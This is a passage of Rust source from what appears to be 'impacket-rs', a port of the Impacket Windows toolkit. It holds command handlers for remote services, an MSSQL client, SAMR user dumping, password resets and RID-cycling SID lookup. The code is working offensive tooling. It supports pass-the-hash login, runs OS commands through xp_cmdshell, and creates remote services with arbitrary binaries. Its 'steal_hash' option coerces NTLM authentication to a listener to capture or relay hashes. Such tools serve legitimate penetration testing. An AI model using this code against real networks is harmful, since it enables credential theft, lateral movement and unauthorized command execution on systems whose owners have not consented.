                                format!("\"{}\"=\"{}\"\n", vname, text.replace('\\', "\\\\").replace('"', "\\\""))
                            }
                        }
                        4 => {
                            let val = if vdata.len() >= 4 { u32::from_le_bytes([vdata[0], vdata[1], vdata[2], vdata[3]]) } else { 0 };
                            if vname.is_empty() {
                                format!("@=dword:{:08x}\n", val)
                            } else {
                                format!("\"{}\"=dword:{:08x}\n", vname, val)
                            }
                        }
                        _ => {
                            let hex = vdata.iter().map(|b| format!("{:02x}", b)).collect::<Vec<_>>().join(",");
                            if vname.is_empty() {
                                format!("@=hex({:x}):{}\n", vtype, hex)
                            } else {
                                format!("\"{}\"=hex({:x}):{}\n", vname, vtype, hex)
                            }
                        }
                    };
                    reg_content.push_str(&entry);
                }
                if let Some(ref dest_file) = file_path {
                    if let Err(e) = std::fs::write(dest_file, &reg_content) {
                        eprintln!("[-] Failed writing export file '{}': {}", dest_file, e);
                    } else {
                        println!("[+] Exported registry key to '{}'", dest_file);
                    }
                } else {
                    println!("{}", reg_content);
                }
                if !subkey.is_empty() {
                    let _ = client.close_key(&target_handle);
                }
            }
            _ => unreachable!(),
        }

        let _ = client.close_key(&root_handle);
        Ok(())
    })();

    if let Err(e) = result {
        eprintln!("[-] reg error: {}", e);
        std::process::exit(1);
    }
}

fn cmd_services(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: services <TARGET> <action> [options]");
        println!();
        println!("Target Specification: [[domain/]user[:password]@]<host>");
        println!();
        println!("Actions:");
        println!("  list                                      List services available on target");
        println!("  status -name <NAME>                       Query current service status");
        println!("  config -name <NAME>                       Query service configuration");
        println!("  start  -name <NAME>                       Start a service");
        println!("  stop   -name <NAME>                       Stop a service");
        println!("  delete -name <NAME>                       Delete a service");
        println!("  create -name <NAME> -display <D> -path <P> Create a new service");
        println!("  change -name <NAME> [options]             Modify service configuration");
        println!();
        println!("Options:");
        println!("  -name <NAME>            Target service name");
        println!("  -display <DISPLAY_NAME> Display name for service");
        println!("  -path <BINARY_PATH>     Binary path on target");
        println!("  -start_type <TYPE>      Start type (boot, system, auto, demand, disabled)");
        println!("  -service_type <TYPE>    Service type (kernel, file_system, own_process, share_process)");
        println!("  -start_name <ACCOUNT>   Account to run under (e.g. LocalSystem)");
        println!("  -hashes LM:NT           NTLM pass-the-hash authentication");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let action = args.get(1).map(|s| s.to_ascii_lowercase()).unwrap_or_else(|| "list".to_string());
    let mut name = String::new();
    let mut display = String::new();
    let mut path = String::new();
    let mut start_name = String::new();
    let mut start_type_val = start_type::SERVICE_DEMAND_START;
    let mut service_type_val = service_type::SERVICE_WIN32_OWN_PROCESS;

    let mut i = 2;
    while i < args.len() {
        match args[i].as_str() {
            "-name" if i + 1 < args.len() => {
                name = args[i + 1].clone();
                i += 1;
            }
            "-display" if i + 1 < args.len() => {
                display = args[i + 1].clone();
                i += 1;
            }
            "-path" if i + 1 < args.len() => {
                path = args[i + 1].clone();
                i += 1;
            }
            "-start_name" if i + 1 < args.len() => {
                start_name = args[i + 1].clone();
                i += 1;
            }
            "-start_type" if i + 1 < args.len() => {
                start_type_val = match args[i + 1].to_ascii_lowercase().as_str() {
                    "boot" | "0" => start_type::SERVICE_BOOT_START,
                    "system" | "1" => start_type::SERVICE_SYSTEM_START,
                    "auto" | "2" => start_type::SERVICE_AUTO_START,
                    "demand" | "3" => start_type::SERVICE_DEMAND_START,
                    "disabled" | "4" => start_type::SERVICE_DISABLED,
                    _ => start_type::SERVICE_DEMAND_START,
                };
                i += 1;
            }
            "-service_type" if i + 1 < args.len() => {
                service_type_val = match args[i + 1].to_ascii_lowercase().as_str() {
                    "kernel" | "1" => service_type::SERVICE_KERNEL_DRIVER,
                    "file_system" | "2" => service_type::SERVICE_FILE_SYSTEM_DRIVER,
                    "own_process" | "16" | "0x10" => service_type::SERVICE_WIN32_OWN_PROCESS,
                    "share_process" | "32" | "0x20" => service_type::SERVICE_WIN32_SHARE_PROCESS,
                    _ => service_type::SERVICE_WIN32_OWN_PROCESS,
                };
                i += 1;
            }
            _ => {}
        }
        i += 1;
    }

    let result = (|| -> Result<(), CoreError> {
        let transport = open_pipe_transport(&spec, "svcctl", IFACE_SCMR)?;
        let mut client = ScmrClient::new(transport);
        let scm = client.open_sc_manager(None, scmr_access::SC_MANAGER_ALL_ACCESS)?;

        match action.as_str() {
            "list" => {
                println!("[*] Querying services from target {} ...", spec.effective_target_ip());
                let services = client.enum_services_status(
                    &scm,
                    service_type::SERVICE_TYPE_ALL,
                    service_state::SERVICE_STATE_ALL,
                )?;
                println!("{:<30} {:<60} {:<15}", "Service Name", "Display Name", "State");
                println!("{:-<30} {:-<60} {:-<15}", "", "", "");
                for svc in &services {
                    println!(
                        "{:<30} {:<60} {:<15}",
                        svc.service_name,
                        svc.display_name,
                        svc.status.state_str()
                    );
                }
                println!();
                println!("[+] Total Services: {}", services.len());
            }
            "status" => {
                if name.is_empty() {
                    return Err(CoreError::ProtocolError("status requires -name <service>".into()));
                }
                let svc_h = client.open_service(&scm, &name, scmr_access::SERVICE_QUERY_STATUS)?;
                let st = client.query_service_status(&svc_h)?;
                println!("[+] Service '{}':", name);
                println!("  State:            {} (0x{:08X})", st.state_str(), st.current_state);
                println!("  Types:            {}", st.type_names().join(", "));
                println!("  Win32 Exit Code:  {}", st.win32_exit_code);
                println!("  Service Exit Code:{}", st.service_specific_exit_code);
                println!("  Check Point:      {}", st.check_point);
                println!("  Wait Hint:        {}", st.wait_hint);
                let _ = client.close_handle(&svc_h);
            }
            "config" => {
                if name.is_empty() {
                    return Err(CoreError::ProtocolError("config requires -name <service>".into()));
                }
                let svc_h = client.open_service(&scm, &name, scmr_access::SERVICE_QUERY_CONFIG)?;
                let cfg = client.query_service_config(&svc_h)?;
                println!("[+] Configuration for service '{}':", name);
                println!("  Display Name:     {}", cfg.display_name);
                println!("  Binary Path:      {}", cfg.binary_path);
                println!("  Start Type:       {} ({})", cfg.start_type, start_type_str(cfg.start_type));
                println!("  Service Type:     0x{:08X}", cfg.service_type);
                println!("  Error Control:    {} ({})", cfg.error_control, error_control_str(cfg.error_control));
                println!(
                    "  Start Name:       {}",
                    if cfg.service_start_name.is_empty() { "LocalSystem" } else { &cfg.service_start_name }
                );
                println!("  Load Order Group: {}", cfg.load_order_group);
                println!("  Tag ID:           {}", cfg.tag_id);
                println!("  Dependencies:     {}", cfg.dependencies);
                let _ = client.close_handle(&svc_h);
            }
            "start" => {
                if name.is_empty() {
                    return Err(CoreError::ProtocolError("start requires -name <service>".into()));
                }
                let svc_h = client.open_service(
                    &scm,
                    &name,
                    scmr_access::SERVICE_START | scmr_access::SERVICE_QUERY_STATUS,
                )?;
                println!("[*] Starting service '{}' ...", name);
                client.start_service(&svc_h)?;
                println!("[+] Service '{}' start request sent successfully.", name);
                let _ = client.close_handle(&svc_h);
            }
            "stop" => {
                if name.is_empty() {
                    return Err(CoreError::ProtocolError("stop requires -name <service>".into()));
                }
                let svc_h = client.open_service(
                    &scm,
                    &name,
                    scmr_access::SERVICE_STOP | scmr_access::SERVICE_QUERY_STATUS,
                )?;
                println!("[*] Stopping service '{}' ...", name);
                let st = client.control_service(&svc_h, scmr_access::SERVICE_CONTROL_STOP)?;
                println!("[+] Service '{}' stopped (state: {}).", name, st.state_str());
                let _ = client.close_handle(&svc_h);
            }
            "delete" => {
                if name.is_empty() {
                    return Err(CoreError::ProtocolError("delete requires -name <service>".into()));
                }
                let svc_h = client.open_service(&scm, &name, 0x0001_0000 /* DELETE */)?;
                println!("[*] Deleting service '{}' ...", name);
                client.delete_service(&svc_h)?;
                println!("[+] Service '{}' deleted successfully.", name);
                let _ = client.close_handle(&svc_h);
            }
            "create" => {
                if name.is_empty() || path.is_empty() {
                    return Err(CoreError::ProtocolError("create requires -name <service> and -path <binary_path>".into()));
                }
                let disp = if display.is_empty() { &name } else { &display };
                println!("[*] Creating service '{}' (Display: '{}', Path: '{}') ...", name, disp, path);
                let svc_h = client.create_service(
                    &scm,
                    &name,
                    Some(disp),
                    scmr_access::SERVICE_ALL_ACCESS,
                    service_type_val,
                    start_type_val,
                    scmr_access::SERVICE_ERROR_IGNORE,
                    &path,
                )?;
                println!("[+] Service '{}' created successfully.", name);
                let _ = client.close_handle(&svc_h);
            }
            "change" => {
                if name.is_empty() {
                    return Err(CoreError::ProtocolError("change requires -name <service>".into()));
                }
                let svc_h = client.open_service(&scm, &name, scmr_access::SERVICE_CHANGE_CONFIG)?;
                println!("[*] Changing configuration for service '{}' ...", name);
                client.change_service_config(
                    &svc_h,
                    service_type_val,
                    start_type_val,
                    0xFFFF_FFFF, // no error control change
                    if path.is_empty() { None } else { Some(&path) },
                    None,
                    if start_name.is_empty() { None } else { Some(&start_name) },
                    if display.is_empty() { None } else { Some(&display) },
                )?;
                println!("[+] Service '{}' configuration updated.", name);
                let _ = client.close_handle(&svc_h);
            }
            other => {
                return Err(CoreError::ProtocolError(format!(
                    "Unknown action '{}'. Valid actions: list, status, config, start, stop, delete, create, change",
                    other
                )));
            }
        }

        let _ = client.close_handle(&scm);
        Ok(())
    })();

    if let Err(e) = result {
        eprintln!("[-] services error: {}", e);
        std::process::exit(1);
    }
}

fn print_mssql_query_result(res: &QueryResult) {
    for msg in &res.messages {
        println!("{}", msg);
    }
    for err in &res.errors {
        eprintln!("[-] SQL Server Error {}: {}", err.number, err.message);
    }
    if !res.columns.is_empty() {
        let col_names: Vec<&str> = res.columns.iter().map(|c| c.name.as_str()).collect();
        println!("{}", col_names.join(" | "));
        let sep_len = col_names.iter().map(|n| n.len()).sum::<usize>()
            + col_names.len().saturating_sub(1) * 3;
        println!("{}", "-".repeat(sep_len.max(20)));
        for row in &res.rows {
            let row_strs: Vec<String> = row
                .values
                .iter()
                .map(|v| match v {
                    Some(s) => s.clone(),
                    None => "NULL".to_string(),
                })
                .collect();
            println!("{}", row_strs.join(" | "));
        }
        println!();
    }
    if res.rows_affected > 0 || res.columns.is_empty() {
        println!("({} rows affected)", res.rows_affected);
    }
}

fn cmd_mssqlclient(args: &[String]) {
    use std::io::{self, Write};

    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: mssqlclient <TARGET> [options]");
        println!();
        println!("Target Specification: [[domain/]user[:password]@]<host>");
        println!();
        println!("Options:");
        println!("  -port <PORT>        SQL Server TCP port (default: 1433)");
        println!("  -db <DATABASE>      Default database catalog (default: master)");
        println!("  -windows-auth       Force Windows Integrated Authentication (SSPI/NTLMv2)");
        println!("  -sql-auth           Force SQL Server native authentication");
        println!("  -hashes LM:NT       NTLM hash for Windows pass-the-hash authentication");
        println!("  -command \"<QUERY>\"  Execute SQL batch query and exit");
        println!("  -steal-hash <IP>    Force outbound NTLM auth to listener via xp_dirtree/xp_fileexist");
        println!();
        println!("Interactive Commands (when -command is omitted):");
        println!("  <SQL QUERY>         Execute SQL query / batch (e.g. SELECT @@VERSION)");
        println!("  use <db>            Switch active database context");
        println!("  enable_xp_cmdshell  Enable xp_cmdshell via sp_configure");
        println!("  disable_xp_cmdshell Disable xp_cmdshell via sp_configure");
        println!("  xp_cmdshell <cmd>   Execute operating system command via xp_cmdshell");
        println!("  steal_hash <IP>     Trigger outbound NTLM coercion via xp_dirtree to listener");
        println!("  help, ?             Show command help");
        println!("  exit, quit, q       Disconnect and exit");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut port: u16 = 1433;
    let mut db = "master".to_string();
    let mut force_windows_auth = false;
    let mut force_sql_auth = false;
    let mut single_command: Option<String> = None;
    let mut steal_hash_target: Option<String> = None;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-port" if i + 1 < args.len() => {
                port = args[i + 1].parse().unwrap_or(1433);
                i += 1;
            }
            "-db" | "-database" if i + 1 < args.len() => {
                db = args[i + 1].clone();
                i += 1;
            }
            "-windows-auth" => {
                force_windows_auth = true;
            }
            "-sql-auth" => {
                force_sql_auth = true;
            }
            "-command" | "-c" if i + 1 < args.len() => {
                single_command = Some(args[i + 1].clone());
                i += 1;
            }
            "-steal-hash" | "-steal-unc" | "-coerce" if i + 1 < args.len() => {
                steal_hash_target = Some(args[i + 1].clone());
                i += 1;
            }
            _ => {}
        }
        i += 1;
    }

    let use_windows_auth = if force_sql_auth {
        false
    } else if force_windows_auth {
        true
    } else {
        !spec.domain.is_empty() || spec.hashes.is_some() || spec.username.contains('\\')
    };

    let host = spec.effective_target_ip();
    let addr = format!("{}:{}", host, port);
    println!("[*] Connecting to MSSQL at {} ...", addr);

    let mut client = match MssqlClient::connect(&addr) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] Connection failed: {}", e);
            std::process::exit(1);
        }
    };
    println!("[+] TDS handshake complete. Server: {}", client.server_name);

    let password_str = spec
        .password
        .as_ref()
        .map(|p| p.expose_secret())
        .unwrap_or("");

    if use_windows_auth {
        let domain = if spec.domain.is_empty() {
            if let Some((d, _)) = spec.username.split_once('\\') {
                d
            } else {
                ""
            }
        } else {
            &spec.domain
        };
        let user = spec.username.split('\\').next_back().unwrap_or(&spec.username);
        println!(
            "[*] Authenticating as Windows user '{}\\{}' (NTLMv2/SSPI) ...",
            domain, user
        );
        if let Err(e) = client.login_windows(
            domain,
            user,
            password_str,
            spec.hashes.as_ref(),
            &db,
        ) {
            eprintln!("[-] Login failed: {}", e);
            std::process::exit(1);
        }
    } else {
        println!("[*] Authenticating as SQL user '{}' ...", spec.username);
        if let Err(e) = client.login_sql(&spec.username, password_str, &db) {
            eprintln!("[-] Login failed: {}", e);
            std::process::exit(1);
        }
    }

    if let Some(ref ver) = client.server_version {
        println!("[+] Logged in successfully: {}", ver);
    } else {
        println!("[+] Logged in successfully (Database: {})", client.database);
    }

    if let Some(ref target) = steal_hash_target {
        println!("[*] Forcing outbound NTLM authentication to '{}' via master..xp_dirtree...", target);
        match client.coerce_unc_auth(target) {
            Ok(()) => {
                println!("[+] Outbound coercion triggered successfully!");
                println!("[*] Check listener ({}) for NetNTLMv2 hash or relayed session.", target);
            }
            Err(e) => {
                eprintln!("[-] Coercion failed: {}", e);
                std::process::exit(1);
            }
        }
        return;
    }

    if let Some(ref cmd) = single_command {
        match client.query(cmd) {
            Ok(res) => print_mssql_query_result(&res),
            Err(e) => {
                eprintln!("[-] Query execution failed: {}", e);
                std::process::exit(1);
            }
        }
        return;
    }

    println!("[*] Type 'help' for commands, 'exit' or 'quit' to disconnect.\n");
    let stdin = io::stdin();
    loop {
        print!("SQL ({})> ", client.database);
        let _ = io::stdout().flush();
        let mut line = String::new();
        if stdin.read_line(&mut line).unwrap_or(0) == 0 {
            break;
        }
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        if trimmed.eq_ignore_ascii_case("exit")
            || trimmed.eq_ignore_ascii_case("quit")
            || trimmed.eq_ignore_ascii_case("q")
        {
            break;
        }
        if trimmed.eq_ignore_ascii_case("help") || trimmed == "?" {
            println!("MSSQL Client Commands:");
            println!("  <SQL QUERY>         Execute raw SQL query / batch (e.g. SELECT @@VERSION)");
            println!("  use <db>            Switch active database context");
            println!("  enable_xp_cmdshell  Enable xp_cmdshell stored procedure");
            println!("  disable_xp_cmdshell Disable xp_cmdshell stored procedure");
            println!("  xp_cmdshell <cmd>   Execute operating system command");
            println!("  exit, quit, q       Disconnect and exit");
            continue;
        }
        if trimmed.starts_with("use ") || trimmed.starts_with("USE ") {
            let target_db = trimmed[4..]
                .trim()
                .trim_matches(';')
                .trim_matches('[')
                .trim_matches(']');
            if let Err(e) = client.use_database(target_db) {
                eprintln!("[-] Failed switching database: {}", e);
            } else {
                println!("[+] Active database switched to '{}'", client.database);
            }
            continue;
        }
        if trimmed.eq_ignore_ascii_case("enable_xp_cmdshell") {
            match client.enable_xp_cmdshell() {
                Ok(()) => println!("[+] xp_cmdshell enabled successfully."),
                Err(e) => eprintln!("[-] Failed enabling xp_cmdshell: {}", e),
            }
            continue;
        }
        if trimmed.eq_ignore_ascii_case("disable_xp_cmdshell") {
            match client.disable_xp_cmdshell() {
                Ok(()) => println!("[+] xp_cmdshell disabled successfully."),
                Err(e) => eprintln!("[-] Failed disabling xp_cmdshell: {}", e),
            }
            continue;
        }
        if let Some(cmd) = trimmed.strip_prefix("xp_cmdshell ") {
            let cmd = cmd.trim();
            match client.xp_cmdshell(cmd) {
                Ok(lines) => {
                    for l in lines {
                        println!("{}", l);
                    }
                }
                Err(e) => eprintln!("[-] xp_cmdshell error: {}", e),
            }
            continue;
        }
        if let Some(target) = trimmed.strip_prefix("steal_hash ").or_else(|| trimmed.strip_prefix("steal_unc ")) {
            let target = target.trim();
            println!("[*] Forcing outbound NTLM authentication to '{}' via master..xp_dirtree...", target);
            match client.coerce_unc_auth(target) {
                Ok(()) => println!("[+] Outbound coercion triggered! Check listener for NetNTLM hash or relay."),
                Err(e) => eprintln!("[-] Coercion error: {}", e),
            }
            continue;
        }

        match client.query(trimmed) {
            Ok(res) => print_mssql_query_result(&res),
            Err(e) => eprintln!("[-] SQL Error: {}", e),
        }
    }
}

fn cmd_samrdump(args: &[String]) {
    print!("{}", version::BANNER);
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let result = (|| -> Result<(), CoreError> {
        let transport = open_pipe_transport(&spec, "samr", IFACE_SAMR)?;
        let mut client = SamrClient::new(transport);
        let server_name = format!(r"\\{}", spec.effective_target_ip());
        let server_handle = client.connect5(&server_name, 0x0000_0230)?;
        let domains = client.enumerate_domains(&server_handle)?;
        println!("[*] Found domain(s):");
        for d in &domains {
            println!(" . {}", d.name);
        }
        for d in &domains {
            if d.name.eq_ignore_ascii_case("Builtin") {
                continue;
            }
            let sid = client.lookup_domain(&server_handle, &d.name)?;
            println!("[*] Domain {} SID: {}", d.name, sid);
            let domain_handle = client.open_domain(&server_handle, 0x0000_0300, &sid)?;
            let users = client.enumerate_users(&domain_handle, 0)?;
            for u in &users {
                // USER_READ_GENERAL | USER_READ_PREFERENCES | USER_READ_LOGON | USER_READ_ACCOUNT.
                match client.open_user(&domain_handle, 0x0002_011B, u.relative_id) {
                    Ok(uh) => match client.query_user_all(&uh) {
                        Ok(info) => {
                            println!(
                                "{}\\{} (RID {}) group={} badpw={} logons={} pwLastSet={:?} neverExpires={} disabled={}",
                                d.name, info.username, info.user_id, info.primary_group_id,
                                info.bad_password_count, info.logon_count,
                                info.password_last_set.to_unix_secs(),
                                info.password_never_expires(), info.account_disabled(),
                            );
                            if !info.full_name.is_empty() {
                                println!("    FullName: {}", info.full_name);
                            }
                            if !info.admin_comment.is_empty() {
                                println!("    AdminComment: {}", info.admin_comment);
                            }
                        }
                        Err(e) => println!("{}\\{} (RID {}) [query failed: {}]", d.name, u.name, u.relative_id, e),
                    },
                    Err(e) => println!("{}\\{} (RID {}) [open failed: {}]", d.name, u.name, u.relative_id, e),
                }
            }
            println!("[*] Received {} users from {}.", users.len(), d.name);
        }
        Ok(())
    })();
    if let Err(e) = result {
        eprintln!("[-] samrdump error: {}", e);
        std::process::exit(1);
    }
}

fn cmd_changepasswd(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs changepasswd <TARGET> -new-pass <NEW> [options]");
        println!("       impacket-rs smbpasswd <TARGET> -new-pass <NEW> [options]");
        println!("  Change or reset user password via MS-SAMR (SMB TCP/445) or Kerberos kpasswd (TCP/464)");
        println!();
        println!("Options:");
        println!("  -new-pass <NEW>        New password to set");
        println!("  -old-pass <OLD>        Old password (if performing self-service change)");
        println!("  -protocol samr|kpasswd Protocol to use (default: samr)");
        println!("  -hashes LM:NT          NTLM pass-the-hash authentication");
        return;
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] usage: changepasswd <TARGET> -new-pass <NEW> [-old-pass <OLD>] [-protocol samr|kpasswd] [-port <PORT>]");
            eprintln!("[-] error: {}", e);
            std::process::exit(1);
        }
    };

    let mut old_pass: Option<String> = spec.password.as_ref().map(|p| p.expose_secret().to_string());
    let mut new_pass: Option<String> = None;
    let mut protocol = "samr".to_string();
    let mut port: Option<u16> = None;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-old-pass" | "-old" => {
                if i + 1 < args.len() {
                    old_pass = Some(args[i + 1].clone());
                    i += 1;
                }
            }
            "-new-pass" | "-new" => {
                if i + 1 < args.len() {
                    new_pass = Some(args[i + 1].clone());
                    i += 1;
                }
            }
            "-protocol" | "-proto" => {
                if i + 1 < args.len() {
                    protocol = args[i + 1].to_ascii_lowercase();
                    i += 1;
                }
            }
            "-port"
                if i + 1 < args.len() => {
                    port = args[i + 1].parse().ok();
                    i += 1;
                }
            _ => {}
        }
        i += 1;
    }

    let new_password = match new_pass {
        Some(p) => p,
        None => {
            eprintln!("[-] error: missing -new-pass <NEW_PASSWORD>");
            std::process::exit(1);
        }
    };

    let host = spec.effective_target_ip();

    if protocol == "kpasswd" {
        let kdc_port = port.unwrap_or(464);
        println!("[*] Using Kerberos kpasswd protocol against {}:{}...", host, kdc_port);

        let nt_hash = if let Some(ref h) = spec.hashes {
            h.nt
        } else if let Some(ref old) = old_pass {
            compute_ntlm_hashes(old).nt
        } else {
            eprintln!("[-] error: Kerberos kpasswd requires existing credentials: provide old password (user:pass@host or -old-pass) or -hashes LM:NT");
            std::process::exit(1);
        };

        let now_unix = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_secs() as i64;

        // Step 1: Request TGT
        println!("[*] Requesting TGT from {}:88 for {}@{}...", host, spec.username, spec.domain);
        let as_rep = match get_tgt_live(host, 88, &spec.domain, &spec.username, &nt_hash, DEFAULT_TIMEOUT) {
            Ok(rep) => rep,
            Err(e) => {
                eprintln!("[-] Failed requesting TGT: {}", e);
                std::process::exit(1);
            }
        };

        let tgt_session = match as_rep.decrypt_tgt_session(&nt_hash) {
            Ok(s) => s,
            Err(e) => {
                eprintln!("[-] Failed decrypting TGT session: {}", e);
                std::process::exit(1);
            }
        };

        // Step 2: Request TGS for kadmin/changepw
        println!("[*] Requesting Service Ticket for kadmin/changepw...");
        let requested_etypes = [
            KerberosEType::Rc4Hmac,
            KerberosEType::Aes256CtsHmacSha1_96,
            KerberosEType::Aes128CtsHmacSha1_96,
        ];
        let tgs_req = Krb5TgsReq::new(
            &spec.domain,
            &spec.username,
            "kadmin/changepw",
            &tgt_session.tgt_ticket,
            &tgt_session.session_key,
            tgt_session.session_key_etype,
            &requested_etypes,
        );

        let tgs_rep = match get_tgs_live(host, 88, &tgs_req, now_unix, DEFAULT_TIMEOUT) {
            Ok(rep) => rep,
            Err(e) => {
                eprintln!("[-] Failed requesting Service Ticket for kadmin/changepw: {}", e);
                std::process::exit(1);
            }
        };

        let (srv_etype, srv_key) = match tgs_rep.decrypt_session_key(&tgt_session.session_key, tgt_session.session_key_etype) {
            Ok(k) => k,
            Err(e) => {
                eprintln!("[-] Failed decrypting Service Ticket session key: {}", e);
                std::process::exit(1);
            }
        };

        // Step 3: Send KPASSWD request
        println!("[*] Sending password change request via kpasswd (TCP/{})...", kdc_port);
        match change_password_kpasswd_live(
            host,
            kdc_port,
            &tgs_rep.ticket_raw,
            &srv_key,
            srv_etype,
            &spec.username,
            &spec.domain,
            &new_password,
            now_unix,
            DEFAULT_TIMEOUT,
        ) {
            Ok(resp) => {
                if resp.result_code == KpasswdResultCode::Success {
                    println!("[+] Password for {}@{} changed successfully!", spec.username, spec.domain);
                } else {
                    eprintln!("[-] KPASSWD rejected: {} - {}", resp.result_code.description(), resp.result_string);
                    std::process::exit(1);
                }
            }
            Err(e) => {
                eprintln!("[-] kpasswd communication error: {}", e);
                std::process::exit(1);
            }
        }
    } else {
        // Default protocol: SAMR
        println!("[*] Using MS-SAMR protocol against \\PIPE\\samr on {}...", host);

        if let Some(ref old) = old_pass {
            // User changing own password via SamrUnicodeChangePasswordUser2 (Opnum 55)
            println!("[*] Executing SamrUnicodeChangePasswordUser2 (unprivileged password change)...");
            let transport = match open_pipe_transport(&spec, "samr", IFACE_SAMR) {
                Ok(t) => t,
                Err(e) => {
                    eprintln!("[-] Failed connecting to \\PIPE\\samr: {}", e);
                    std::process::exit(1);
                }
            };
            let mut client = SamrClient::new(transport);
            let server_name = format!(r"\\{}", host);
            match client.unicode_change_password_user2(&server_name, &spec.username, old, &new_password) {
                Ok(()) => {
                    println!("[+] Password for {} changed successfully via SamrUnicodeChangePasswordUser2!", spec.username);
                }
                Err(e) => {
                    eprintln!("[-] SamrUnicodeChangePasswordUser2 failed: {}", e);
                    std::process::exit(1);
                }
            }
        } else {
            // Administrative password reset via SamrSetInformationUser2 (Opnum 58)
            println!("[*] Executing administrative password reset via SamrSetInformationUser2...");
            let transport = match open_pipe_transport(&spec, "samr", IFACE_SAMR) {
                Ok(t) => t,
                Err(e) => {
                    eprintln!("[-] Failed connecting to \\PIPE\\samr: {}", e);
                    std::process::exit(1);
                }
            };
            let session_key = *transport.session_key();
            let mut client = SamrClient::new(transport);
            let server_name = format!(r"\\{}", host);
            let server_handle = match client.connect5(&server_name, 0x0000_0230) {
                Ok(h) => h,
                Err(e) => {
                    eprintln!("[-] SamrConnect5 failed: {}", e);
                    std::process::exit(1);
                }
            };

            let domains = match client.enumerate_domains(&server_handle) {
                Ok(d) => d,
                Err(e) => {
                    eprintln!("[-] SamrEnumerateDomains failed: {}", e);
                    std::process::exit(1);
                }
            };

            let domain_name = domains
                .into_iter()
                .map(|d| d.name)
                .find(|n| !n.eq_ignore_ascii_case("Builtin"))
                .unwrap_or_else(|| spec.domain.clone());

            let domain_sid = match client.lookup_domain(&server_handle, &domain_name) {
                Ok(s) => s,
                Err(e) => {
                    eprintln!("[-] SamrLookupDomain failed: {}", e);
                    std::process::exit(1);
                }
            };

            let domain_handle = match client.open_domain(&server_handle, 0x0000_0200, &domain_sid) {
                Ok(h) => h,
                Err(e) => {
                    eprintln!("[-] SamrOpenDomain failed: {}", e);
                    std::process::exit(1);
                }
            };

            // Enumerate domain users to find target user RID
            println!("[*] Resolving user RID for '{}'...", spec.username);
            let users = match client.enumerate_users(&domain_handle, 0) {
                Ok(u) => u,
                Err(e) => {
                    eprintln!("[-] SamrEnumerateUsers failed: {}", e);
                    std::process::exit(1);
                }
            };

            let user_entry = users.into_iter().find(|u| u.name.eq_ignore_ascii_case(&spec.username));
            let rid = match user_entry {
                Some(u) => u.relative_id,
                None => {
                    eprintln!("[-] User '{}' not found in domain '{}'", spec.username, domain_name);
                    std::process::exit(1);
                }
            };

            println!("[*] Found user '{}' with RID {}", spec.username, rid);
            let access_mask = samr_user_access::USER_FORCE_PASSWORD_CHANGE | samr_user_access::USER_SET_PASSWORD;
            let user_handle = match client.open_user(&domain_handle, access_mask, rid) {
                Ok(h) => h,
                Err(e) => {
                    eprintln!("[-] SamrOpenUser failed: {}", e);
                    std::process::exit(1);
                }
            };

            println!("[*] Setting new password using transport session key...");
            match client.set_user_password(&user_handle, &new_password, &session_key) {
                Ok(()) => {
                    println!("[+] Password for {} reset successfully via SamrSetInformationUser2!", spec.username);
                }
                Err(e) => {
                    eprintln!("[-] SamrSetInformationUser2 failed: {}", e);
                    std::process::exit(1);
                }
            }
        }
    }
}

fn cmd_lookupsid(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: lookupsid <TARGET> [-hashes LM:NT] [-rights] [maxRid]");
        println!();
        println!("Options:");
        println!("  -rights            Query and display privileges/rights (MS-LSAD LsarEnumerateAccountRights) for each resolved SID");
        println!("  maxRid             Maximum RID to enumerate (default: 1100)");
        println!("  -hashes LM:NT      NTLM pass-the-hash authentication");
        return;
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let show_rights = args.iter().any(|a| a == "-rights" || a == "-privs");
    // Optional trailing maxRid (bare numeric arg).
    let max_rid: u32 = args
        .iter()
        .skip(1)
        .find_map(|a| a.parse::<u32>().ok())
        .unwrap_or(1100);

    let result = (|| -> Result<(), CoreError> {
        // Discover the account-domain SID over SAMR, then resolve RIDs over LSAT.
        let (domain_name, domain_sid) = samr_account_domain(&spec)?;
        println!("[*] Domain SID is: {} ({})", domain_sid, domain_name);

        let transport = open_pipe_transport(&spec, "lsarpc", IFACE_LSAT)?;
        let mut lsat = LsatClient::new(transport, spec.compat_profile);
        let system_name = format!(r"\\{}", spec.effective_target_ip());
        let policy = lsat.open_policy(&system_name, 0x0200_0000)?;

        let mut sids = Vec::new();
        for rid in 500..=max_rid {
            let mut s = domain_sid.clone();
            s.sub_authorities.push(rid);
            sids.push(s);
        }
        // Resolve in batches; each batch's results line up with its RID range.
        let mut resolved = 0usize;
        for (batch_idx, chunk) in sids.chunks(64).enumerate() {
            let names = lsat.lookup_sids(&policy, chunk)?;
            for (i, n) in names.iter().enumerate() {
                if n.name.is_empty() || n.sid_type == impacket_msrpc::SidNameUse::Unknown {
                    continue;
                }
                let rid = 500 + (batch_idx * 64 + i) as u32;
                println!("{}: {}\\{} ({})", rid, n.domain, n.name, n.sid_type.name());
                if show_rights {
                    let principal_sid = &chunk[i];
                    if let Ok(rights) = lsat.enumerate_account_rights(&policy, principal_sid) {
                        if !rights.is_empty() {
                            println!("    Privileges/Rights: {}", rights.join(", "));
                        }
                    }
                }
                resolved += 1;
            }
        }
